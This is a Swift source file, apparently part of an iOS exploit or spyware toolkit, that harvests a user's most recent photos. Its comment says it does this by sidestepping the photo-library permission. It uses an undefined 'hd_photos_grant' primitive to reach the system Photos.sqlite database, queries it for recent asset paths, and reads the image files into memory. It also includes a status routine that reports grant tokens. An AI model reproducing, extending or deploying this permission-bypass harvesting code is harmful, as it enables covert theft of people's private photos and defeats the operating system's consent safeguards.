import Foundation
import SQLite3

/// Reads the camera roll through the Photos file provider instead of the
/// photo-library permission: the asset database names the files, and each
/// file is granted individually through the same traversal.
enum MediaHarvest {
    struct Item {
        let name: String
        let data: Data
    }

    static func recentPhotos(limit: Int = 8) -> [Item] {
        let dbPath = "/private/var/mobile/Media/PhotoData/Photos.sqlite"
        let grant = hd_photos_grant(dbPath) ?? [:]
        guard (grant["ok"] as? NSNumber)?.boolValue == true else { return [] }
        let rows = assets(in: dbPath, limit: limit)
        guard !rows.isEmpty else { return [] }
        var out: [Item] = []
        for (directory, filename) in rows {
            guard out.count < limit else { break }
            let path = "/private/var/mobile/Media/" + directory
                + "/" + filename
            let fileGrant = hd_photos_grant(path) ?? [:]
            guard (fileGrant["ok"] as? NSNumber)?.boolValue == true else {
                continue
            }
            guard let data = try? Data(
                contentsOf: URL(fileURLWithPath: path)
            ), data.count > 0, data.count <= 2 * 1024 * 1024 else { continue }
            out.append(Item(name: filename, data: data))
        }
        return out
    }

    static func status() -> String {
        let dbPath = "/private/var/mobile/Media/PhotoData/Photos.sqlite"
        let grant = hd_photos_grant(dbPath) ?? [:]
        let ok = (grant["ok"] as? NSNumber)?.boolValue == true
        let token = (grant["tokenBytes"] as? NSNumber)?.intValue ?? -1
        let entries = (grant["entries"] as? NSNumber)?.intValue ?? -1
        let count = ok ? assets(in: dbPath, limit: 5).count : -1
        return "photos: grant=\(ok ? 1 : 0) tok=\(token)B/\(entries) db=\(count)"
    }

    private static func assets(
        in path: String, limit: Int
    ) -> [(String, String)] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var stmt: OpaquePointer?
        let sql = """
        SELECT ZDIRECTORY, ZFILENAME FROM ZASSET
        WHERE ZFILENAME IS NOT NULL AND ZDIRECTORY IS NOT NULL
        ORDER BY ZCREATIONDATE DESC LIMIT \(limit)
        """
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
              let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var out: [(String, String)] = []
        while sqlite3_step(prepared) == SQLITE_ROW {
            guard let dir = sqlite3_column_text(prepared, 0),
                  let name = sqlite3_column_text(prepared, 1) else {
                continue
            }
            out.append((String(cString: dir), String(cString: name)))
        }
        return out
    }
}
